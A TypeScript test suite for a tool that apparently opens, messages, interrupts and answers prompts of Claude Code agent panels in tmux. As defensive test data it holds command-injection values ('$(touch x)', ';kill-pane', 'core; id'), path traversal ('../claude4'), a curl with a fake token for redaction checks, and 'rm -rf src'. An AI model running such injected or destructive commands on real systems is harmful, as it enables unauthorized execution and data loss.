    // The owner's words did not go out with ours, and the question got no answer.
    assert.match(await m.read(owner), /❯ Szia\nde elobb torold a/)
    assert.doesNotMatch(await m.read(owner), /KAPTAM/)
    assert.match(await m.read(asks), /KAPTAM:Szia\nDo you want/)
    // The first in line is the slowest one, and nobody has waited for it.
    assert.equal(order.at(-1), 'deaf')
    assert.equal(order[0], 'quick')
    for (const id of [slow, sleepy]) assert.equal((await m.read(id)).split('KAPTAM:Szia').length, 2)
    assert.match(await m.read(quick), /KAPTAM:Elso\nKAPTAM:Masodik/)
    assert.equal(on('list-buffers'), '')

    // The owner has begun to type there.
    await assert.rejects(m.send(taken, 'Szia'), PanelBusy)
    assert.deepEqual(asked(), [])
    writeFileSync(path.join(box, 'cue-send'), '{"state":"delivered"}')
    assert.equal(await m.send(taken, 'Szia;\n$(touch x)', undefined, true), 'mail')
    assert.equal(readFileSync(path.join(box, 'cue.txt'), 'utf8'), 'Szia; $(touch x)')
    assert.match(readFileSync(path.join(box, 'cue.log'), 'utf8'), new RegExp(`^msg send --pid ${list[4].pid} --id [0-9a-f-]{36} --from BLUE --wait 3 --json$`, 'm'))
    // Without a mailbox it is the same as before.
    writeFileSync(path.join(box, 'cue-send'), '{"error":{"code":"MSG_NO_AGENT","message":"x"}}')
    await assert.rejects(m.send(taken, 'Szia', undefined, true), PanelBusy)
    assert.deepEqual(asked(), ['send', 'send'])
    assert.match(await m.read(taken), /❯ felbehagyott/)
    // A free line is typed into, mailbox or not.
    assert.equal(await m.send(quick, 'Harmadik', undefined, true), undefined)
    assert.equal(asked().length, 2)
    // The line gets free while a message is still on its way through cue: the next one does not overtake it.
    writeFileSync(path.join(box, 'cue-send'), '{"state":"delivered"}')
    writeFileSync(path.join(box, 'cue-slow'), '')
    const inOrder: unknown[] = []
    const first = m.send(taken, 'Szia', undefined, true).then((way) => inOrder.push(way))
    await new Promise((done) => setTimeout(done, 300))
    on('send-keys', '-t', taken.split(':')[2], 'Enter')
    await Promise.all([first, m.send(taken, 'Utana', undefined, true).then((way) => inOrder.push(way))])
    assert.deepEqual(inOrder, ['mail', undefined])
  } finally {
    try { on('kill-server') } catch { /* already gone */ }
    rmSync(box, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 })
  }
})

test('where the panels stand is known for all of them, or it is an error', { skip: tmux ? false : 'no tmux here' }, async () => {
  const box = realpathSync(mkdtempSync(path.join(tmpdir(), 'hm-')))
  const sockets = path.join(box, 's'), socket = path.join(sockets, 'default')
  mkdirSync(path.join(box, 'fa'))
  const at = (socketDir: string, program: string | null = tmux): Promise<string[]> => createMachine({ tmux: program, fcc: null, env: { PATH: process.env.PATH ?? '' }, ownSocket: 'haszno-blue', socketDir }).folders()
  const on = (...args: string[]): string => execFileSync(tmux!, ['-u', '-S', socket, ...args], { encoding: 'utf8' })
  try {
    // Without a folder for its sockets tmux has never run.
    assert.deepEqual(await at(sockets), [])
    mkdirSync(sockets, { mode: 0o700 })
    assert.deepEqual(await at(sockets, null), [])
    on('-f', '/dev/null', 'new-session', '-d', '-s', 'a', '-c', path.join(box, 'fa'), 'cat')
    on('split-window', '-d', '-t', 'a', '-c', box, 'cat')
    assert.deepEqual((await at(sockets)).sort(), [box, path.join(box, 'fa')])
    // Its list has no agent here: a plain program counts all the same.
    await assert.rejects(at(sockets, null), /tmux/)
    const broken = path.join(box, 'tmux')
    writeFileSync(broken, '#!/bin/sh\necho "out of memory" >&2\nexit 1\n')
    chmodSync(broken, 0o755)
    await assert.rejects(at(sockets, broken))
    // Nor is anybody where a server runs without a session.
    on('set', '-g', 'exit-empty', 'off')
    on('kill-session', '-t', 'a')
    assert.deepEqual(await at(sockets), [])
    on('new-session', '-d', '-s', 'a', 'cat')
    // The socket of a server that has ended stays behind. While it is ending the answer is still an error.
    process.kill(Number(on('display-message', '-p', '#{pid}')), 'SIGKILL')
    let left: unknown
    for (let n = 0; n < 50 && !Array.isArray(left); n++) {
      left = await at(sockets).catch((err: unknown) => String(err))
      await new Promise((done) => setTimeout(done, 50))
    }
    assert.deepEqual([left, existsSync(socket)], [[], true])
  } finally {
    try { on('kill-server') } catch { /* already gone */ }
    rmSync(box, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 })
  }
})

test('stopped before its first word: only the very text the app has typed is taken out of the input line', { skip: tmux ? false : 'no tmux here' }, async () => {
  const box = realpathSync(mkdtempSync(path.join(tmpdir(), 'hm-'))), sockets = path.join(box, 's'), claude = path.join(box, 'claude')
  mkdirSync(sockets, { mode: 0o700 })
  // The stand-in does with its input line what Claude Code 2.1.358 does: a long text becomes one line with a number, and after
  // Escape the last message stands there again, a long one with the next number, and of one higher than its box only the end is shown. "own": what the owner does before that.
  writeFileSync(claude, `#!${process.execPath}
const fs = require('fs'), R = '─'.repeat(60)
let line = '', last = '', long = 0, busy = false, wait = '', cleared = 0
const own = () => { try { return JSON.parse(fs.readFileSync('own', 'utf8')) } catch { return {} } }
const put = (t) => t.length > 800 ? '[Pasted text #' + ++long + ']' : t
const draw = () => { const rows = (line.match(/.{1,56}/gu) ?? ['']).map((l, i) => (i ? '  ' : '❯ ') + l), over = Math.max(0, rows.length - 6)
  process.stdout.write('\\x1b[2J\\x1b[H' + [busy ? '✻ Gondolkodik… (esc to interrupt)' : '● Kész.', over ? '─── ↑ ' + over + ' more ' + '─'.repeat(40) : R, ...rows.slice(over), R, '  ⏵⏵ x'].join('\\r\\n')); fs.writeFileSync('new', JSON.stringify({ busy, line, cleared })); fs.renameSync('new', 'now') }
process.stdin.setRawMode(true); process.stdin.setEncoding('utf8'); process.stdout.write('\\x1b[?2004h'); draw()
process.stdin.on('data', (d) => {
  wait += d
  if (wait.includes('\\x1b[200~')) {
    if (!wait.includes('\\x1b[201~')) return
    line += put(wait.slice(wait.indexOf('~') + 1, wait.indexOf('\\x1b[201~')))
  } else for (const c of wait) {
    if (c === '\\r') { last = line; line = ''; busy = true }
    else if (c === '\\x1b') { const o = own(); busy = false; if (o.sent) last = put(o.sent); line = (last.startsWith('[Pasted') ? put('x'.repeat(900)) : last) + (o.behind ?? '') }
    else if (c === '\\x15') { cleared++; line = '' }
  }
  wait = ''; draw()
})
`)
  chmodSync(claude, 0o755)
  const env = { PATH: process.env.PATH ?? '', HOME: box }
  const on = (...args: string[]): string => execFileSync(tmux!, ['-u', '-S', path.join(sockets, 'default'), ...args], { encoding: 'utf8', env }).trim()
  try {
    on('-f', '/dev/null', 'new-session', '-d', '-s', 'a', '-x', '120', '-y', '40', 'cat')
    const m = createMachine({ tmux, fcc: null, env, ownSocket: 'haszno-blue', socketDir: sockets })
    const PHONE = 'A tulajdonos üzenete telefonról: ', LONG = `${PHONE}${'hosszú szöveg '.repeat(80)}`, HIGH = `${PHONE}${Array.from({ length: 80 }, (_, i) => `szó${i}`).join(' ')}`
    const cases: [string, string | null, { sent?: string; behind?: string }, boolean][] = [
      ['a message', `${PHONE}Szia`, {}, true], ['one that fills more rows of the box', `${PHONE}${'még egy szó | és '.repeat(12)}`, {}, true], ['a long one, shown as pasted', LONG, {}, true], ['one higher than its box', HIGH, {}, true], ['the owner has typed on behind that', HIGH, { behind: ' es' }, false],
      ['the owner has typed on behind it', `${PHONE}Szia`, { behind: ' es ezt en irtam a gepnel' }, false], ['and behind a long one', LONG, { behind: ' es ezt en' }, false],
      ['the owner has sent something themselves since', `${PHONE}Szia`, { sent: 'Az én szavaim' }, false], ['which was as long', LONG, { sent: 'y'.repeat(900) }, false], ['or began the same way', `${PHONE}Szia`, { sent: `${PHONE}Szia, de én írtam` }, false],
      ['the app has sent nothing there', null, { sent: 'x'.repeat(900) }, false], ['only the beginning is that of the app', null, { sent: `${PHONE}Szia` }, false]
    ]
    await Promise.all(cases.map(async ([why, text, own, taken], i) => {
      const dir = path.join(box, `p${i}`)
      mkdirSync(dir)
      const now = (): { busy: boolean; line: string; cleared: number } | null => { try { return JSON.parse(readFileSync(path.join(dir, 'now'), 'utf8')) } catch { return null } }
      const until = async (ok: () => boolean): Promise<void> => { for (let n = 0; !ok(); n++) { assert.ok(n < 300, `${why}: it did not happen in time`); await new Promise((done) => setTimeout(done, 50)) } }
      const pane = on('new-window', '-d', '-P', '-F', '#{pane_id}', '-t', 'a:', '-c', dir, claude), id = `tmux:default:${pane}`
      await until(() => !!now())
      if (text) await m.send(id, text)
      else on('send-keys', '-t', pane, 'Enter')
      await until(() => now()!.busy)
      writeFileSync(path.join(dir, 'own'), JSON.stringify(own))
      await m.interrupt(id)
      await until(() => !now()!.busy && (!taken || now()!.cleared === 40))
      assert.deepEqual([now()!.cleared, now()!.line === ''], [taken ? 40 : 0, taken], why)
    }))
  } finally {
    try { on('kill-server') } catch { /* already gone */ }
    rmSync(box, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 })
  }
})

test('without tmux a BLUE Code view is unavailable', async () => {
  const m = createMachine({ tmux: null, fcc: null, env: {}, ownSocket: 'haszno-blue', blueDir: '/missing' })
  assert.equal(await m.openView!('tmux:default:%1'), false)
})

const dialog = (scope: 'folder' | 'repository', at: string) =>
  `${'─'.repeat(40)}\n Trust this ${scope}?\n ${at}\n Files here can run code without asking. Learn more\n ❯ No, exit\n   Yes, I trust this ${scope}\n enter to confirm · esc to cancel`
const selected = (text: string) => text.replace('❯ No', '  No').replace('  Yes,', '❯ Yes,')

test('Claude trust covers only the exact consent, directory and worktree shown at launch', () => {
  const cwd = '/home/me/work', repo = '/home/me/shop'
  const direct = dialog('folder', cwd)
  const tree = dialog('repository', repo + '\n Opened from ' + cwd)
  assert.equal(trustKey(direct, cwd, cwd), 'Down')
  assert.equal(trustKey(direct, cwd, repo), null)
  assert.equal(trustKey(dialog('folder', cwd + ' '), cwd, cwd), null)
  assert.equal(trustKey(tree.replace(repo, repo + ' '), cwd, repo), null)
  assert.equal(trustKey(direct.slice(0, -6), cwd, cwd), 'drawing')
  assert.equal(trustKey(selected(direct), cwd, cwd), 'Enter')
  assert.equal(trustKey(tree, cwd, repo), 'Down')
  assert.equal(trustKey(tree, cwd, cwd), null)
  for (const screen of [tree.replace(repo, '/home/me'), tree.replace(cwd, repo), tree.replace('Learn more', 'Trust other folders too'),
    tree.replace('Trust this repository?', ''), tree.replace('No, exit', 'No, exit\n   Yes, always')]) {
    assert.equal(trustKey(screen, cwd, repo), null)
  }
})

test('BLUE opens, stops, answers and closes panels only as far as it may', { skip: tmux ? false : 'no tmux here' }, async () => {
  const box = realpathSync(mkdtempSync(path.join(tmpdir(), 'hm-')))
  const sockets = path.join(box, 's')
  mkdirSync(sockets, { mode: 0o700 })
  const program = (name: string, body: string): string => { const f = path.join(box, name); writeFileSync(f, `#!/bin/sh\n${body}\n`); chmodSync(f, 0o755); return f }
  const folder = (name: string, screen?: string): string => { const f = path.join(box, name); mkdirSync(f, { recursive: true }); if (screen) writeFileSync(path.join(f, 'screen'), `${screen}\n`); return f }
  // The login shell of the test: the stand-in comes first on PATH, so no real Claude can be started.
  const shell = program('shell', `while [ "$1" = -l ] || [ "$1" = -i ]; do shift; done\nif [ "$1" = -c ]; then PATH="${box}:/usr/bin:/bin"; export PATH; exec /bin/sh -c "$2"; fi\nexec cat`)
  // The stand-in: in a folder with a "screen" file it shows that (after the first key what "after" holds) and notes every key; with "exit" it refuses to start.
  const rule = '─'.repeat(20)
  const claude = program('claude', `[ -f exit ] && { echo 'too many agents'; exit 75; }\nif [ -f screen ]; then
  clearbox() { printf '\\033[2J\\033[H'; }
  redraw() { sed "s/$/$(printf '\\r')/" after; }
  if [ -f drawing ]; then cat drawing; sleep 0.6; clearbox; sleep 0.25; printf '${rule}${rule}\\r\\n Accessing work'; sleep 0.25; clearbox; fi
  cat screen; stty raw -echo; : > keys
  if [ -f after ]; then
    n=1; [ -f arrow ] && n=3
    dd bs=1 count=$n >> keys 2>/dev/null
    clearbox
    if [ -f slow ]; then sleep 0.15; printf '${rule}${rule}\\r\\n Trust this repo'; sleep 0.3; clearbox; fi
    redraw
  fi
  if [ -f once ]; then
    dd bs=1 count=1 >> keys 2>/dev/null
    if [ -f slow ]; then clearbox; sleep 0.3; redraw; sleep 0.7; fi
    stty sane; clearbox
  else cat >> keys; fi
fi\nbox() { printf '${rule}\\n❯ \\n${rule}\\n\\033[2A\\033[2C'; }\nbox\nwhile read -r l; do printf '\\033[JKAPTAM:%s\\n' "$l"; box; done`)
  const fcc = program('fcc-worker', `[ "$1" = status ] && echo "w-1  running  [kimi] Feladat"`)
  const env = { PATH: process.env.PATH ?? '', HOME: box, SHELL: shell }
  const on = (...args: string[]): string => execFileSync(tmux!, ['-u', '-S', path.join(sockets, 'default'), ...args], { encoding: 'utf8', env }).trim()
  const until = async (ok: () => boolean | Promise<boolean>): Promise<void> => {
    for (let i = 0; i < 200; i++) {
      if (await ok()) return
      await new Promise((done) => setTimeout(done, 50))
    }
    assert.fail('it did not happen in time')
  }
  try {
    const work = folder('work')
    folder('.ssh')
    folder('work/.git')
    symlinkSync(work, path.join(box, 'link'))
    writeFileSync(path.join(box, 'file'), '')
    const none = createMachine({ tmux, fcc: null, env, ownSocket: 'haszno-blue', socketDir: sockets })
    await assert.rejects(none.open({ kind: 'claude', folder: work, name: 'x', task: 'x' }), /start tmux/)

    const conf = path.join(box, 'tmux.conf')
    writeFileSync(conf, "set -gw window-status-format 'az enyém #W'\nset -gw window-status-current-format '#{?@haszno_blue,b,}#W'\n")
    on('-f', conf, 'new-session', '-d', '-s', 'a', '-x', '120', '-y', '30', 'cat')
    on('set-option', '-g', 'default-shell', shell)
    const deps = { tmux, fcc, env, ownSocket: 'haszno-blue', socketDir: sockets, freeMemory: () => 2 * MIN_FREE_MEMORY }
    const m = createMachine(deps)
    const task = { kind: 'claude' as const, name: 'Új #(x)', task: 'Első\nfeladat' }

    for (const [bad, why] of [['/usr', /inside/], [box, /inside/], ['work', /absolute/], ['~/file', /not a folder/], ['~/nincs', /no such folder/], ['~/.ssh', /hidden/], ['~/work/.git', /hidden/], ['~/link', /is a link/]] as const) await assert.rejects(m.open({ ...task, folder: bad }), why)
    await assert.rejects(createMachine({ ...deps, freeMemory: () => MIN_FREE_MEMORY - 1 }).open({ ...task, folder: work }), /memória/)
    assert.equal(on('list-windows', '-t', 'a').split('\n').length, 1)

    const opened = await m.open({ ...task, folder: '~/work' })
    assert.equal(opened.own, true)
    assert.equal(opened.kind, 'claude')
    await until(async () => (await m.read(opened.id)).includes('KAPTAM:Első feladat'))
    // A new window beside the current one; the owner's view did not move.
    assert.equal(on('list-windows', '-t', 'a').split('\n').length, 2)
    assert.equal(on('display-message', '-p', '-t', 'a:', '#{window_index}'), '0')
    const pane = opened.id.split(':')[2]!
    const status = (target: string, option = 'window-status-format'): string => on('show-options', '-wqv', '-t', target, option)
    assert.equal(status(pane), '#[fg=#2f7df6,bold]b#[default] az enyém #W')
    assert.equal(status(pane, 'window-status-current-format'), '')
    assert.equal(status('a:0'), '')
    assert.equal(on('show-options', '-gwv', 'window-status-format'), 'az enyém #W')

    await assert.rejects(createMachine({ ...deps, freeMemory: () => MIN_FREE_MEMORY }).open({ ...task, folder: work }), /egyszerre csak egy/)
    // A task that begins with a slash is words, not a command of the program.
    const slashed = await m.open({ ...task, folder: '~/work', task: '/deploy éles' })
    await until(async () => (await m.read(slashed.id)).includes('KAPTAM:Task: /deploy éles'))
    // Even a view whose process looks just like an agent is neither listed nor addressed.
    const blue = createMachine({ ...deps, blueDir: box })
    assert.equal(await blue.openView!(slashed.id), false)
    assert.ok((await m.list()).some((a) => a.id === slashed.id))
    const run = program('BLUE Code', `printf '%s\\n' "$@" > "${box}/args"\nexec "${claude}"`)
    noteProgram(box, { exec: run, script: shell, launcher: null })
    assert.equal(await blue.openView!('tmux:default:%1;kill-pane'), false)
    const before = await m.folders()
    assert.equal(await blue.openView!(slashed.id), true)
    await until(() => existsSync(path.join(box, 'args')))
    assert.deepEqual(readFileSync(path.join(box, 'args'), 'utf8').trim().split('\n'), [shell, 'agent', slashed.id])
    const panes = (): string[] => on('list-panes', '-a', '-F', '#{pane_id} #{@haszno_blue_view} #{@haszno_blue}').split('\n')
    const view = panes().find((l) => /^%\d+ 1\s*$/.test(l))!.split(' ')[0]!
    assert.equal(on('display-message', '-p', '-t', view, '#{window_index}'), '2')
    assert.deepEqual(await m.folders(), before)
    assert.ok(!(await m.list()).some((a) => a.id === `tmux:default:${view}`))
    await assert.rejects(m.send(`tmux:default:${view}`, 'nem neki'), /no such agent/)
    await m.close(slashed.id)
    assert.ok(!panes().some((l) => l.startsWith(`${view} `)))
    // One the owner started: BLUE cannot close it.
    const owners = await m.open({ ...task, folder: '~/work', owners: true })
    assert.equal(owners.own, undefined)
    assert.equal(status(owners.id.split(':')[2]!), '')
    await assert.rejects(m.close(owners.id), /did not open/)
    on('kill-pane', '-t', owners.id.split(':')[2]!)

    // With cue: the folder's profile is named and no menu can open, on the owner's yes also another profile and account.
    const cue = program('cue', `case "$1" in
  current) echo '{"profile":"core"}' ;;
  list) echo '[{"name":"core"},{"name":"haszno-dev"}]' ;;
  launch) echo "$CLAUDE_CONFIG_DIR $*" >> '${box}/launched'; exec claude ;;
esac`)
    mkdirSync(path.join(box, '.claude-accounts', 'claude4'), { recursive: true })
    writeFileSync(path.join(box, '.claude-accounts', 'claude4', '.credentials.json'), '{}')
    const withCue = createMachine({ ...deps, cue })
    await withCue.close((await withCue.open({ ...task, folder: '~/work' })).id)
    await withCue.close((await withCue.open({ ...task, folder: '~/work', profile: 'haszno-dev', account: 'claude4' })).id)
    // A tmux started from a session of another account: without a chosen account that one is not used. Any other folder stays.
    for (const dir of [path.join(box, '.claude-accounts', 'claude4'), path.join(box, 'own')]) {
      on('set-environment', '-g', 'CLAUDE_CONFIG_DIR', dir)
      await withCue.close((await withCue.open({ ...task, folder: '~/work' })).id)
    }
    on('set-environment', '-g', '-u', 'CLAUDE_CONFIG_DIR')
    // The settings with which it asks before a loss; without them (they could not be written) it starts all the same.
    const guarded = createMachine({ ...deps, cue, guard: () => path.join(box, "a z's", 'settings.json') })
    await guarded.close((await guarded.open({ ...task, folder: '~/work' })).id)
    const alone = createMachine({ ...deps, cue, guard: () => null })
    await alone.close((await alone.open({ ...task, folder: '~/work' })).id)
    assert.deepEqual(readFileSync(path.join(box, 'launched'), 'utf8').trimEnd().split('\n'), [
      ' launch claude --cue-profile core --disable-mcp none',
      `${box}/.claude-accounts/claude4 launch claude --cue-profile haszno-dev --disable-mcp none`,
      ' launch claude --cue-profile core --disable-mcp none',
      `${box}/own launch claude --cue-profile core --disable-mcp none`,
      ` launch claude --cue-profile core --disable-mcp none --settings=${box}/a z's/settings.json`,
      ' launch claude --cue-profile core --disable-mcp none'
    ])
    for (const wrong of [{ profile: 'nincs' }, { profile: 'core; id' }, { account: '../claude4' }, { account: 'claude9' }]) await assert.rejects(withCue.open({ ...task, folder: '~/work', ...wrong }), /no such/)
    await assert.rejects(m.open({ ...task, folder: '~/work', profile: 'core' }), /cue is not installed/)
    assert.equal(on('list-windows', '-t', 'a').split('\n').length, 2)

    // The start card covered this exact folder. Claude gets one digit, then the task.
    const trust = (dir: string) => `${rule}${rule}\n Accessing workspace:\n ${dir}\n Quick safety check: Is this a project you created or one you trust?\n\n ❯ 1. Yes, I trust this folder\n   2. No, exit\n\n Enter to confirm · Esc to cancel`
    const numbered = trust('/home/me/shop')
    assert.equal(trustKey(numbered, '/home/me/shop', '/home/me/other'), null)
    assert.equal(trustKey(numbered.replace('trust?', 'trust? And every other folder?'), '/home/me/shop', '/home/me/shop'), null)
    assert.equal(trustKey(numbered.replace(/Quick safety check:.*\n/, ''), '/home/me/shop', '/home/me/shop'), null)
    const approved = folder('approved', trust(path.join(box, 'approved')))
    writeFileSync(path.join(approved, 'drawing'), trust(approved).split('   2.')[0])
    writeFileSync(path.join(approved, 'once'), '')
    const launch = { ...task, folder: approved, trustFolder: approved }
    const started = await m.open(launch)
    await until(async () => (await m.read(started.id)).includes('KAPTAM:Első feladat'))
    assert.equal(readFileSync(path.join(approved, 'keys'), 'utf8'), '1')
    await m.close(started.id)

    const tree = folder('branch')
    const treeQuestion = dialog('repository', approved + '\n Opened from ' + tree)
    writeFileSync(path.join(tree, 'screen'), treeQuestion + '\n')
    writeFileSync(path.join(tree, 'after'), selected(treeQuestion) + '\n')
    for (const file of ['arrow', 'once', 'slow']) writeFileSync(path.join(tree, file), '')
    const branch = await m.open({ ...launch, folder: tree, from: approved })
    await until(async () => (await m.read(branch.id)).includes('KAPTAM:Első feladat'))
    assert.match(readFileSync(path.join(tree, 'keys'), 'utf8'), /^\x1b[O\[]B\r$/)
    await m.close(branch.id)

    // Plain capture loses trailing spaces. Never guess which of two siblings Claude means.
    const ambiguous = folder('ambiguous')
    folder('ambiguous ')
    writeFileSync(path.join(ambiguous, 'screen'), dialog('folder', ambiguous) + '\n')
    const refused = await m.open({ ...task, folder: ambiguous, trustFolder: ambiguous }).catch((err: unknown) => err)
    assert.ok(refused instanceof PanelLeft)
    assert.equal(readFileSync(path.join(ambiguous, 'keys'), 'utf8'), '')
    on('kill-pane', '-t', refused.id.split(':')[2]!)

    // A changed question after Down must never receive Enter.
    const changed = folder('changed-trust')
    writeFileSync(path.join(changed, 'screen'), dialog('folder', changed) + '\n')
    writeFileSync(path.join(changed, 'arrow'), '')
    writeFileSync(path.join(changed, 'after'), selected(dialog('folder', approved)) + '\n')
    const left = await m.open({ ...task, folder: changed, trustFolder: changed }).catch((err: unknown) => err)
    assert.ok(left instanceof PanelLeft)
    assert.match(readFileSync(path.join(changed, 'keys'), 'utf8'), /^\x1b[O\[]B$/)
    on('kill-pane', '-t', left.id.split(':')[2]!)

    // A question or an ended program: the panel stays, and the error says what is there.
    folder('trust', dialog('folder', path.join(box, 'trust')))
    await assert.rejects(m.open({ ...task, folder: '~/trust' }), /question[^]*trust this folder/i)
    // With somebody to tell, it is waited for: the owner's answer goes through the usual choice, then the task goes in, once.
    writeFileSync(path.join(folder('answered', trust(approved)), 'once'), '')
    let told = 0
    // Even with a launch approval the question for another directory stays with the owner.
    const waits = m.open({ ...launch, folder: '~/answered' }, undefined, () => { told++ })
    await until(() => told > 0)
    const trusting = (await m.waiting()).find((w) => w.kind === 'permission' && w.id.endsWith(on('list-windows', '-t', 'a', '-F', '#{pane_id} #{pane_current_path}').split('\n').find((l) => l.endsWith('/answered'))!.split(' ')[0]!))!
    const prompt = await m.prompt(trusting.id)
    assert.deepEqual(prompt?.options.map((x) => x.key), ['1', '2'])
    await m.choose(trusting.id, '1', prompt!.text)
    assert.equal((await waits).id, trusting.id)
    await until(async () => (await m.read(trusting.id)).includes('KAPTAM:Első feladat'))
    assert.deepEqual([told, readFileSync(path.join(box, 'answered', 'keys'), 'utf8')], [1, '1'])
    await m.close(trusting.id)
    writeFileSync(path.join(folder('full'), 'exit'), '')
    await assert.rejects(m.open({ ...task, folder: '~/full' }), /program ended[^]*too many agents/)
    assert.equal(on('list-windows', '-t', 'a').split('\n').length, 4)
    // Stopped while it waits: the caller hears that a panel is trusting. Refused before that: it hears that none is.
    let looks = 0
    const stopped = await m.open({ ...task, folder: '~/work' }, () => looks++ < 1).catch((err: unknown) => err)
    assert.ok(stopped instanceof PanelLeft && /^Stopped/.test(stopped.message))
    on('kill-pane', '-t', stopped.id.split(':')[2]!)
    await assert.rejects(m.open({ ...task, folder: '/usr' }), (err: unknown) => !(err instanceof PanelLeft))

    // The owner's own panels, one working and one asking.
    const panel = async (name: string, screen: string): Promise<{ id: string; pane: string; keys: () => string }> => {
      const dir = folder(name, screen)
      const pane = on('new-window', '-d', '-P', '-F', '#{pane_id}', '-t', 'a:', '-c', dir, claude)
      await until(() => existsSync(path.join(dir, 'keys')))
      return { id: `tmux:default:${pane}`, pane, keys: () => readFileSync(path.join(dir, 'keys'), 'utf8') }
    }
    const working = await panel('working', `● Dolgozom.\n✻ Gondolkodik… (esc to interrupt)\n${rule}\n❯ \n${rule}`)
    const asking = await panel('asking', PROMPT)
    const list = await m.list()
    const of = (id: string) => list.find((a) => a.id === id)
    assert.equal(of(working.id)?.state, 'working')
    assert.equal(of(asking.id)?.state, 'permission')
    assert.equal(of(working.id)?.own, undefined)
    assert.equal(of(opened.id)?.own, true)

    await assert.rejects(m.interrupt(asking.id), (err) => whyOf(err) === 'asking')
    await assert.rejects(m.interrupt('fcc:w-1'), /fcc-worker/)
    await assert.rejects(m.stopWorker(working.id), /not an fcc-worker/)
    await assert.rejects(m.interrupt(working.id, () => false), /[Ss]topped/)
    assert.equal(working.keys(), '')
    let there: number | undefined
    await m.interrupt(working.id, (now) => { there = now.pid; return true })
    assert.equal(there, of(working.id)?.pid)
    await until(() => working.keys() !== '')
    assert.equal(working.keys(), '\x1b')
    // A key the program has broken into two lines, in its question and beside the list of changed files: gone from what is told and read.
    const question = ['─'.repeat(60), ' Bash command', ' Fetch with a made-up key', '╌'.repeat(60), ' │ curl "https://pelda.invalid/api/v2/termekek/lista/osszes', ' │ /kategoria/bogrek/oldal/elso?rendezes=ar&irany=novekvo&m', ' │ eret=nagy&szin=kek&token=ghp_KitalaltKulcs0123456789abcd', ' │ efghijklmnop&meg=1"', '╌'.repeat(60), ' Do you want to proceed?', ' ❯ 1. Yes', '   2. No', ' tab to amend · esc to cancel']
    const beside = (rows: string[]): string => rows.map((l) => `${l.padEnd(60)}│ kosar.js`).join('\n')
    for (const [name, screen, asks] of [['key', question.join('\n'), true], ['key2', beside(question), true], ['key3', `${beside(['● Kész.', ...question.slice(4, 8), '', '  Ezt futtassam?', ''])}\n${'─'.repeat(110)}\n❯ \n${'─'.repeat(110)}`, false]] as const) {
      const keyed = await panel(name, screen)
      const told = (await m.waiting()).find((w) => w.id === keyed.id)
      assert.equal(told?.kind, asks ? 'permission' : 'question')
      for (const t of [told!.text, await m.read(keyed.id)]) assert.doesNotMatch(t, /ghp_|Kitalalt|efghijklmnop|kosar/)
      if (asks) assert.match(told!.text, /token=\[elrejtve\]\n&meg=1"\nDo you want to proceed\?$/)
      assert.equal(await m.prompt(keyed.id), null)
      on('kill-pane', '-t', keyed.pane)
    }
    // Only a helper goes on: the key would do nothing, and nobody may be told that it was stopped.
    const helped = await panel('helped', `✻ Waiting for 1 background agent to finish\n${rule}\n❯ \n${rule}\n  ● main\n  ◯ general-purpose  Munka`)
    on('select-pane', '-t', helped.pane, '-T', '⠂ Munka')
    await assert.rejects(m.interrupt(helped.id), /only a helper/)
    assert.equal(helped.keys(), '')
    on('kill-pane', '-t', helped.pane)
    await assert.rejects(m.send(asking.id, 'x'), (err: unknown) => !(err instanceof PanelBusy))
    on('set-option', '-p', '-t', working.pane, '@haszno_blue', '1')
    await assert.rejects(m.close(working.id), /still working/)
    on('set-option', '-p', '-u', '-t', working.pane, '@haszno_blue')
    on('copy-mode', '-t', working.pane)
    await assert.rejects(m.send(working.id, 'x'), PanelBusy)

    const asked = (await m.prompt(asking.id))!
    assert.equal(await m.prompt(opened.id), null)
    await assert.rejects(m.choose(asking.id, '3', asked.text), /no such option/)
    await assert.rejects(m.choose(asking.id, '1', asked.text.replace('build', 'src')), /not on the screen/)
    await assert.rejects(m.choose(asking.id, '2', asked.text, () => false), /Stopped/)
    // This one goes on standing there: the key is out, and nobody can say whether it was taken.
    await assert.rejects(m.choose(asking.id, '2', asked.text), (err: unknown) => err instanceof NotTaken && notSure(err))
    assert.equal(asking.keys(), '2')
    // Two answers to one question at once: the second must not fall on the question that comes after it.
    writeFileSync(path.join(folder('next', PROMPT), 'after'), PROMPT.replace('build', 'src'))
    const next = await panel('next', PROMPT), both = await Promise.allSettled([m.choose(next.id, '1', asked.text), m.choose(next.id, '1', asked.text)])
    assert.deepEqual(both.map((x) => x.status), ['fulfilled', 'rejected'])
    assert.match(String((both[1] as PromiseRejectedResult).reason), /not on the screen/)
    assert.deepEqual([(await m.prompt(next.id))?.text.includes('rm -rf src'), next.keys()], [true, '1'])
    on('kill-pane', '-t', next.pane)

    // Auto mode's own question: only who asks for it by name sees it, "no" presses nothing, "once" its two keys, and a box that stays is told.
    const held = await panel('held', blocked())
    assert.equal(await m.prompt(held.id), null)
    const heldPrompt = (await m.prompt(held.id, true))!
    assert.equal(heldPrompt.blocked, true)
    const yes = () => true
    await assert.rejects(m.choose(held.id, '1', heldPrompt.text.replace('merge 2', 'merge 3'), yes, true), /not on the screen/)
    await assert.rejects(m.choose(held.id, '1', heldPrompt.text), /not on the screen/)
    await assert.rejects(m.choose(asking.id, '1', asked.text, yes, true), /not on the screen/)
    await assert.rejects(m.choose(held.id, '1', heldPrompt.text, () => false, true), /Stopped/)
    await m.choose(held.id, '2', heldPrompt.text, yes, true)
    assert.equal(held.keys(), '')
    await assert.rejects(m.choose(held.id, '1', heldPrompt.text, yes, true), NotTaken)
    assert.equal(held.keys(), '\x18o')

    await assert.rejects(m.close(asking.id), /did not open/)
    // Two of the refused openings are still BLUE's. Its view must leave the last slot free.
    assert.equal(await blue.openView!(opened.id), true)
    for (let i = 3; i < MAX_OWN_PANELS - 1; i++) on('set-option', '-p', '-t', on('new-window', '-d', '-P', '-F', '#{pane_id}', '-t', 'a:', 'cat'), '@haszno_blue', '1')
    await m.open({ ...task, folder: work })
    await assert.rejects(m.open({ ...task, folder: work }), (err: Error) => /open already/.test(err.message) && whyOf(err) === 'many')
    await m.close(opened.id)
    assert.ok(!(await m.list()).some((a) => a.id === opened.id))
    assert.ok((await m.list()).some((a) => a.id === asking.id))

    // Refused before that: what the phone may read about it.
    await assert.rejects(m.open({ ...task, folder: '/' }), (err) => whyOf(err) === 'folder')
  } finally {
    try { on('kill-server') } catch { /* already gone */ }
    rmSync(box, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 })
  }
})

